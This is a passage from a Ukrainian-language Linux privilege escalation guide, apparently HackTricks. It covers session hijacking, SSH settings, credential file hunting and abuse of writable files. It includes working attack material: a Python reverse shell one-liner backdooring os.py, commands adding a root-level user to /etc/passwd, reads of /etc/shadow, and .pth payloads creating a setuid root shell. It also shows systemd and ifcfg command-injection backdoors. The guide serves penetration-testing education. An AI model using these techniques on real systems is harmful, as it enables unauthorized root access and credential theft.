screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Перехоплення сеансів screen — розташування сокетів (у деяких системах один із них є символічним посиланням на інший): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Під’єднання до сеансу**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>Перехоплення сеансів tmux

Це була проблема **старих версій tmux**. Мені не вдалося перехопити сеанс tmux (v2.1), створений користувачем root, будучи непривілейованим користувачем.

**Перелік сеансів tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Розташування сокетів (у деяких системах один із них є символічним посиланням на інший) — перехоплення сеансів tmux: tmux -S /tmp/dev sess ls Перелік сеансів із використанням цього сокета; можна запустити сеанс tmux через цей сокет...](<../../images/image (837).png>)

**Під’єднання до сеансу**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Перегляньте **машину Valentine з HTB** як приклад.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Передбачуваний генератор псевдовипадкових чисел OpenSSL у Debian — CVE-2008-0166

Ключі, згенеровані вразливими збірками OpenSSL у Debian або похідних дистрибутивах протягом історичного періоду вразливості, можуть мати передбачувану випадковість; поточний дистрибутив хоста або виправлена версія OpenSSL не дають змоги встановити, як було згенеровано старіший ключ. Перевірте **конкретний ключ** за відповідним історичним чорним списком і з’ясуйте його походження. У [посібнику Debian з `ssh-vulnkey`](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) описано перевірку відкритих ключів і `authorized_keys`, а в [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) зафіксовано виправлення OpenSSL. Запис у файлі `authorized_keys` привілейованого облікового запису є приводом для подальшої перевірки на підвищення привілеїв лише тоді, коли відповідний закритий ключ можна отримати й ефективна політика SSH досі приймає цей ключ для цього облікового запису; слабкий ключ **хоста** сам по собі не є обліковими даними для входу. Замініть скомпрометовані ключі та видаліть старі дозволи на їх використання.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Цікаві параметри конфігурації SSH

- **PasswordAuthentication:** визначає, чи дозволена автентифікація за паролем. Типовим значенням у OpenSSH є `yes`; конфігурація дистрибутива може його перевизначити.
- **PubkeyAuthentication:** визначає, чи дозволена автентифікація за відкритим ключем. Типове значення — `yes`.
- **PermitEmptyPasswords**: якщо автентифікацію за паролем дозволено, визначає, чи дозволяє сервер вхід до облікових записів із порожніми паролями. Типове значення — `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Файли керування входом

Ці файли визначають, хто може входити в систему та як:

- **`/etc/nologin`**: якщо файл існує, він блокує вхід для користувачів, крім root, і показує його повідомлення.
- **`/etc/securetty`**: обмежує місця, звідки root може входити в систему (список дозволених TTY).
- **`/etc/motd`**: банер після входу (може розкривати відомості про середовище або технічне обслуговування).

### <span class="translation-source-anchor" id="permitrootlogin"></span>Дозволити вхід root

Визначає, чи може root входити через ssh. Типове значення в OpenSSH upstream — `prohibit-password`; конфігурація дистрибутива може його перевизначити. Можливі значення:

- `yes`: root може входити за допомогою пароля та приватного ключа
- `without-password` або `prohibit-password`: root може входити лише за допомогою приватного ключа
- `forced-commands-only`: root може входити лише за допомогою приватного ключа, якщо задано параметри команд
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Довірені центри сертифікації SSH для користувачів

`TrustedUserCAKeys` задає відкриті ключі, яким sshd довіряє підписувати сертифікати **користувачів** . Якщо відповідний приватний ключ CA доступний для читання користувачеві з нижчими привілеями, з’ясуйте, хто може отримати сертифікат і від імені яких облікових записів він може пройти автентифікацію. `AuthorizedPrincipalsFile` або `AuthorizedPrincipalsCommand` можуть обмежити прийнятні імена; якщо не налаштовано жоден із них, сертифікат має містити ім’я цільового облікового запису. `PermitRootLogin prohibit-password` блокує автентифікацію root за паролем, але може дозволяти автентифікацію за сертифікатом. Сам факт наявності шляху до ключа не доводить наявності доступу: перевірте пару відкритого й приватного ключів, чинні правила `Match`, політику облікового запису, парольну фразу ключа, відкликання та прийнятні алгоритми підпису. Не додавайте байти приватного ключа до результатів переліку. Див. [посібник з конфігурації сервера OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Приватний ключ CA також може бути доступним для використання **без можливості читання** поточним користувачем, якщо правило делегування привілеїв дозволяє йому запускати необмежену команду [підписувача сертифікатів, наприклад `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) від імені власника ключа. Зіставте точну дозволену команду та аргументи з доступом облікового запису підписувача до ключа, відкритим ключем CA, якому довіряє чинна конфігурація sshd, дозволеним принципалом для цільового облікового запису, строком дії сертифіката та політикою входу цього облікового запису. Сама по собі делегована команда підписувача або файл довіреного CA не доводить наявності доступу до іншого облікового запису; не підписуйте тестовий сертифікат під час пасивного переліку.

Про окремий шлях довіри до CA для кожного облікового запису див. [плутанину з роздільником принципала в сертифікатах SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>Файл авторизованих ключів

Визначає файли з відкритими ключами, які можна використовувати для автентифікації користувачів. Можна вказувати такі маркери, як `%h`, які буде замінено домашнім каталогом. **Можна вказати абсолютні шляхи** (які починаються з `/`) або **відносні шляхи від домашнього каталогу користувача**. Наприклад:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Ця конфігурація означає, що під час спроби входу за допомогою **приватного** ключа користувача «**testusername**» ssh порівняє відкритий ключ із вашого ключа з ключами у файлах `/home/testusername/.ssh/authorized_keys` і `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Пересилання агента SSH дає змогу **використовувати локальні ключі SSH, замість того щоб залишати ключі** (без парольних фраз!) на сервері. Отже, ви зможете **підключитися** через ssh **до вузла** , а звідти **перейти на інший** вузол **за допомогою** **ключа** , що зберігається на **початковому вузлі**.

Цей параметр потрібно встановити у `$HOME/.ssh.config` ось так:

```
Host example.com
  ForwardAgent yes
```

Зверніть увагу: якщо `Host` має значення `*`, щоразу, коли користувач підключається до іншої машини, цей хост матиме доступ до ключів (що становить загрозу безпеці).

Файл `/etc/ssh_config` може **перевизначити** ці **параметри** й дозволити або заборонити цю конфігурацію.\
Файл `/etc/sshd_config` може **дозволити** або **заборонити** пересилання ssh-agent за допомогою ключового слова `AllowAgentForwarding` (типово дозволено).

Якщо ви виявили, що у середовищі налаштовано пересилання агента, прочитайте цю сторінку, оскільки **можливо, ви зможете скористатися цим, щоб підвищити привілеї**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Цікаві файли

### <span class="translation-source-anchor" id="profiles-files"></span>Файли профілів

Файл `/etc/profile` і файли в `/etc/profile.d/` — це **скрипти, які виконуються, коли користувач запускає нову оболонку**. Тому, якщо ви можете **записувати або змінювати будь-який із них, то зможете підвищити привілеї**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Якщо знайдете підозрілий скрипт профілю, перевірте його на наявність **конфіденційних даних**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Файли Passwd/Shadow

Залежно від ОС файли `/etc/passwd` і `/etc/shadow` можуть мати інші назви або резервні копії. Тому рекомендується **знайти їх усі** та **перевірити, чи можна їх прочитати** , щоб з'ясувати, **чи містяться у файлах хеші** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Іноді у файлі `/etc/passwd` (або його аналогу) можна знайти **хеші паролів** .

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Доступний для запису /etc/passwd

Спершу створіть пароль за допомогою однієї з наведених команд.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Потім додайте користувача `hacker` і вкажіть створений пароль.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Наприклад: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Тепер можна скористатися командою `su` з обліковими даними `hacker:hacker`.

Або скористайтеся наведеними нижче рядками, щоб додати фіктивного користувача без пароля.\
УВАГА: це може знизити поточний рівень безпеки машини.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

ПРИМІТКА: На платформах BSD файл `/etc/passwd` розташовано за шляхами `/etc/pwd.db` і `/etc/master.passwd`; файл `/etc/shadow` також має назву `/etc/spwd.db`.

Перевірте, чи можете ви **записувати в деякі важливі файли**. Наприклад, чи можете ви записувати в **файл конфігурації служби**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Наприклад, якщо на машині працює сервер **Tomcat** і ви можете **змінити файл конфігурації служби Tomcat у /etc/systemd/,** тоді можна змінити рядки:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Ваш бекдор буде виконано під час наступного запуску Tomcat.

### <span class="translation-source-anchor" id="check-folders"></span>Перевірте каталоги

У таких каталогах можуть міститися резервні копії або цікава інформація: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (імовірно, останній ви не зможете прочитати, але спробуйте).

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Незвичне розташування/файли власника

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Змінені файли за останні хвилини

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Файли баз даних SQLite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Для доступних для читання баз даних застосунків перевірте назви таблиць і стовпців на наявність імен користувачів і хешів паролів. Виявлення хешу, відновлення пароля до нього та підтвердження повторного використання пароля для локального облікового запису — це окремі етапи; звичайного 32-символьного шістнадцяткового рядка недостатньо, щоб зробити висновок про MD5 або доступ до облікового запису.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_файли history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Якщо в доступній для читання історії оболонки є команда `sudo`, за якою йде короткий рядок, схожий на пароль, вручну перегляньте сусідні рядки. Пароль, введений у звичайному запиті `sudo`, не зберігається в історії оболонки; наступний рядок може бути лише випадковим введенням в оболонку, а не доказом правильності пароля. Маркер `.sudo_as_admin_successful` фіксує попереднє використання, а не поточні повноваження.

### <span class="translation-source-anchor" id="hidden-files"></span>Приховані файли

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Скрипти/бінарні файли в PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Вебфайли**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Резервні копії**

Переглядайте доступні для читання файли в каталогах резервних копій, а також файли, у **назвах** яких є `backup`: архів із незрозумілою назвою або зашифрованим розширенням усе одно може містити старі дані застосунку. Зашифрований архів — лише потенційне джерело витоку. Відновлення пароля, перегляд його вмісту, отримання хешу застосунку та повторне використання цього пароля для облікового запису Unix — це окремі етапи, які потрібно перевірити; наявність хешу в архіві не підтверджує можливість локального входу.

Доступні для читання резервні копії віртуальних машин також слід перевірити. Конфігурація VirtualBox `.vbox` може вказувати на підключені образи `.vdi` і містити метадані зашифрованого ключа диска; [у документації VirtualBox зазначено, що зашифрований ключ даних зберігається в конфігурації віртуальної машини](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Щоб провести автономний аналіз диска, мають бути доступні і конфігурація, і образ. Гостьовий том може мати власний [рівень шифрування LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), для якого потрібен окремий ключ. Навіть після авторизованого розшифрування старий скрипт або конфігурація можуть містити пароль; перш ніж називати це локальним підвищенням привілеїв, переконайтеся, що облікові дані досі чинні для облікового запису хоста, а його ефективна політика `sudo` дозволяє виконувати привілейовану команду. Під час пасивного переліку зафіксуйте шляхи й дозволи, не копіюючи, не розшифровуючи та не монтувавши образи.

Переглядаючи доступний для читання архів, спершу виведіть список назв файлів у ньому, перш ніж щось розпаковувати: там можуть бути приховані файли автентифікації, матеріали з кодами відновлення або ключі SSH, навіть якщо активні копії захищені. Назви файлів лише вказують на можливий напрямок пошуку; окремо перевірте самі матеріали та повторне використання облікового запису.

Насамперед перевіряйте **доступні для читання архіви резервних копій, що належать іншому користувачеві** , особливо архіви, власником яких є root, і ті, до яких надає доступ членство в групі. Старий архів може містити конфігурацію або секрет автентифікації, навіть якщо активна копія захищена. Для локального інтерфейсу керування резервними копіями, наприклад [Backrest](https://garethgeorge.github.io/backrest/), перевірте ефективний обліковий запис служби, а також те, чи може користувач із нижчими привілеями читати її конфігурацію або автентифікуватися в інтерфейсі. Його [хуки](https://garethgeorge.github.io/backrest/docs/hooks) та [інтерфейс команд restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) можуть працювати з файловими й командними привілеями демона; самої лише прив’язки слухача до loopback-інтерфейсу недостатньо, щоб визначити рівень впливу. `passwordBcrypt` у Backrest — це хеш bcrypt у кодуванні base64 у його [коді автентифікації](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), а не звичайний текстовий пароль. Перш ніж вважати відкритий архів або інтерфейс користувача межею привілеїв, перевірте ідентифікатор служби, наявність придатних для використання облікових даних і доступ до відповідного плану чи сховища.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Відомі файли, що містять паролі

Перегляньте код [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS): він шукає **кілька можливих файлів, які можуть містити паролі**.\
**Ще один цікавий інструмент** , який можна для цього використати, — [**LaZagne**](https://github.com/AlessandroZ/LaZagne): це застосунок із відкритим кодом для отримання великої кількості паролів, збережених на локальному комп’ютері під керуванням Windows, Linux або Mac.

Якщо файл `/etc/guacamole/guacamole.properties` доступний для читання, перевірте в ньому параметри підключення до баз даних `mysql-*`, `postgresql-*` або `sqlserver-*`. Якщо обліковий запис має право читати таблиці Guacamole JDBC, у `guacamole_connection_parameter` можуть міститися збережені значення SSH-параметрів `username`, `password`, `private-key` або `passphrase`. Спершу перегляньте ідентифікатори підключень і назви параметрів, а потім — лише відповідні рядки; збережене значення може бути динамічним токеном або посиланням на сховище секретів, а не придатним для повторного використання секретом. Див. [схему Guacamole JDBC](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) та [параметри SSH-підключення](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

[Менеджер паролів pswm](https://github.com/Julynx/pswm#usage) за замовчуванням зберігає зашифроване сховище у `~/.local/share/pswm/pswm`. Якщо сховище іншого користувача видиме, перевірте його власника та чи справді ваш обліковий запис може його читати. Сам шлях до сховища не розкриває облікових даних: відновлення його головного пароля, пошук придатного для повторного використання пароля облікового запису та перевірка привілеїв цього облікового запису — окремі кроки.

[Типова база даних Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) розташована в `~/.passpie/`; у ній є зв’язка ключів `.keys` та зашифровані файли облікових даних `.pass` у каталогах груп. Видимий каталог бази даних лише підказує шлях: перевірте доступ до ключа й відповідного зашифрованого запису, наявність потрібної головної парольної фрази та те, чи належать відновлені облікові дані обліковому запису з вищими привілеями. Passpie також підтримує [користувацькі шляхи до бази даних](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), тому типовий шлях не є вичерпним. Автоматизоване перерахування має виводити метадані, не експортувавши облікові дані й не показуючи матеріал ключів.

### <span class="translation-source-anchor" id="logs"></span>Журнали

Якщо ви можете читати журнали, у них можна знайти **цікаву або конфіденційну інформацію**. Що дивніший журнал, то цікавішим він буде (імовірно).\
Крім того, деякі «**погано**» налаштовані (із бекдором?) **журнали аудиту** можуть дозволити вам **записувати паролі** в журнали аудиту, як пояснюється в цій публікації: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Для **читання журналів дуже стане в пригоді група** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group).

### <span class="translation-source-anchor" id="shell-files"></span>Файли оболонки

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Пошук типових облікових даних/регулярних виразів

Також перевірте файли, у назві **яких** або вмісті **яких** є слово «**password**», а також перевірте журнали на IP-адреси й електронні адреси або скористайтеся регулярними виразами для пошуку хешів.\
Не буду тут описувати, як усе це робити, але якщо вам цікаво, перегляньте останні перевірки, які виконує [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>Файли з правом запису

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Перехоплення бібліотек Python

Якщо ви знаєте, **звідки** запускатиметься скрипт Python, і **можете записувати** у цю папку або **змінювати бібліотеки Python**, можете змінити бібліотеку ОС і додати до неї бекдор (якщо можете записувати в папку, звідки запускатиметься скрипт Python, скопіюйте туди бібліотеку os.py).

Щоб **додати бекдор до бібліотеки** , просто допишіть у кінець бібліотеки os.py наведений нижче рядок (змініть IP-адресу й порт):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Доступний для запису файл `.pth`, який обробляє `site.addsitedir()`

Не вважайте `site.addsitedir(DIR)` еквівалентом `sys.path.append(DIR)`. Ця функція також обробляє всі файли `*.pth` у `DIR`. Рядок, що починається з `import`, за яким іде пробіл або табуляція, виконується як код Python. Рядки зі шляхами натомість інтерпретуються відносно каталогу сайту й додаються лише тоді, коли відповідні шляхи існують.<sup>[[38]](#references)</sup>

Це стає підвищенням привілеїв, якщо програма Python, дозволена для запуску через sudo або іншим чином привілейована, викликає `site.addsitedir()` для каталогу, доступного для запису поточному користувачеві або одній із його груп. Код із `.pth` виконується під час налаштування шляху імпорту привілейованою програмою, ще до виконання її звичайної дії.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Виконуваний вміст `.pth` має міститися в одному рядку, але крапка з комою дає змогу розмістити кілька інструкцій. Наприклад, під час запуску від root можна створити копію Bash із setuid; запускайте Bash із параметром `-p`, щоб зберегти ефективний ідентифікатор.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Параметр `-S` лише вимикає автоматичну ініціалізацію Python-модуля `site`. Він не захищає програму, яка явно імпортує `site` і викликає `site.addsitedir()`. Приберіть каталоги, доступні зловмиснику для запису, зі шляхів імпорту привілейованих програм і вимагайте, щоб каталог і його файли `.pth` належали лише привілейованому адміністратору та були доступні для запису тільки йому.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Експлуатація logrotate

Привілейоване завдання `logrotate` може створити шлях для запису файлів від імені іншого користувача, якщо під час ротації воно обробляє журнал у каталозі, який користувач із нижчими привілеями може замінити або перенаправити. Сам факт, що журнал доступний для запису, — лише зачіпка. Перевірте точне активне правило та його директиви `create`, `olddir` і `su`; ефективний ідентифікатор планувальника; права на запис і пошук у батьківському каталозі журналу; а також чи дозволяють встановлена збірка й політика змінювати призначення. Щоб запис у файл запуску команд призвів до їх виконання, пізніше привілейована оболонка також має завантажити цей файл. Перевірте розклад, правило, версію/пакетування та метадані шляхів, не запускаючи ротацію й не намагаючись скористатися гонкою.

> [!TIP]
> Не вважайте `3.18.0` або будь-який рядок версії сам по собі межею, що визначає можливість експлуатації. У [журналі змін upstream](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) зафіксовано посилення захисту каталогів і символічних посилань у кількох випусках, а дистрибутиви можуть переносити виправлення до старіших версій. У [посібнику upstream](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) рекомендується використовувати `su`, коли root виконує ротацію журналів у каталогах, контрольованих непривілейованими користувачами; перевірте фактичне правило та його реальну поведінку.

Докладнішу інформацію про вразливість можна знайти на цій сторінці: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Цю вразливість можна використати за допомогою [**logrotten**](https://github.com/whotwagner/logrotten).

Ця вразливість дуже схожа на [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(журнали nginx),** тож щоразу, коли ви виявляєте можливість змінювати журнали, перевіряйте, хто ними керує, і чи можете ви підвищити привілеї, замінивши журнали символічними посиланнями.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Посилання на вразливість:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Файл `ifcfg-*` є приводом для подальшої перевірки, якщо користувач із нижчими привілеями може його створити або змінити **і** привілейований механізм активації мережі зчитуватиме саме цей файл. Перевірте фактичні дозволи на файл і каталог, вибраний інтерфейс, установлену реалізацію `ifup`/`ifdown` і того, хто її запускає. Самої лише можливості запису у файл недостатньо для виконання коду. У [посібнику Red Hat із налаштування мережі в RHEL 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) застарілі мережеві скрипти відокремлено від NetworkManager: останній сам по собі не запускає перші. У [документації RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) зазначено, що стандартні `ifup`/`ifdown` використовують NetworkManager, а необов’язковий застарілий пакет містить скрипти оболонки.

У системі, де справді використовуються привілейовані застарілі скрипти, присвоєння в `ifcfg-*`, яке зчитується оболонкою без лапок, наприклад `NAME=`, може перетнути межу виконання коду. Перевірте точний парсер, значення та шлях активації; не робіть висновків про інтерпретацію оболонкою на основі назви файлу чи наявності NetworkManager. Обгортка, дозволена через sudo, яка записує введені викликачем дані у файл `ifcfg-*`, а потім запускає застарілий `ifup`, є окремим шляхом до цієї межі, навіть якщо викликач не може редагувати файл безпосередньо.

Наприклад: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Зверніть увагу на пробіл між Network і /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd і rc.d**

Каталог `/etc/init.d` містить **скрипти** для System V init (SysVinit) — **класичної системи керування службами Linux**. Вони містять команди для `start`, `stop`, `restart`, а іноді й `reload` служб. Їх можна виконувати безпосередньо або через символічні посилання в `/etc/rc?.d/`. У системах Redhat альтернативний шлях — `/etc/rc.d/init.d`.

Натомість `/etc/init` пов’язаний з **Upstart** — новішою системою **керування службами** , запровадженою Ubuntu, яка використовує файли конфігурації для завдань керування службами. Попри перехід на Upstart, скрипти SysVinit досі використовуються поряд із конфігураціями Upstart завдяки шару сумісності Upstart.

**systemd** — це сучасна система ініціалізації та менеджер служб, що пропонує розширені можливості, як-от запуск демонів на вимогу, керування автоматичним монтуванням і знімки стану системи. Файли розміщуються в `/usr/lib/systemd/` для пакетів дистрибутива та в `/etc/systemd/system/` для змін адміністратора, що спрощує адміністрування системи.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Інші хитрощі

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Підвищення привілеїв через NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Вихід з обмежених оболонок


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### <span class="translation-source-anchor" id="cisco---vmanage"></span>Cisco — vManage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Фреймворки для отримання root-доступу на Android: зловживання каналом менеджера

Фреймворки для отримання root-доступу на Android зазвичай перехоплюють системний виклик, щоб надати менеджеру в просторі користувача доступ до привілейованих функцій ядра. Слабка автентифікація менеджера (наприклад, перевірка підписів на основі порядку FD або ненадійні схеми паролів) може дати змогу локальному застосунку видати себе за менеджера й отримати права root на пристроях, де вже є root-доступ. Докладніше та про способи експлуатації читайте тут:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Виявлення служби VMware Tools із локальним підвищенням привілеїв (CWE-426) через виконання на основі регулярних виразів (CVE-2025-41244)

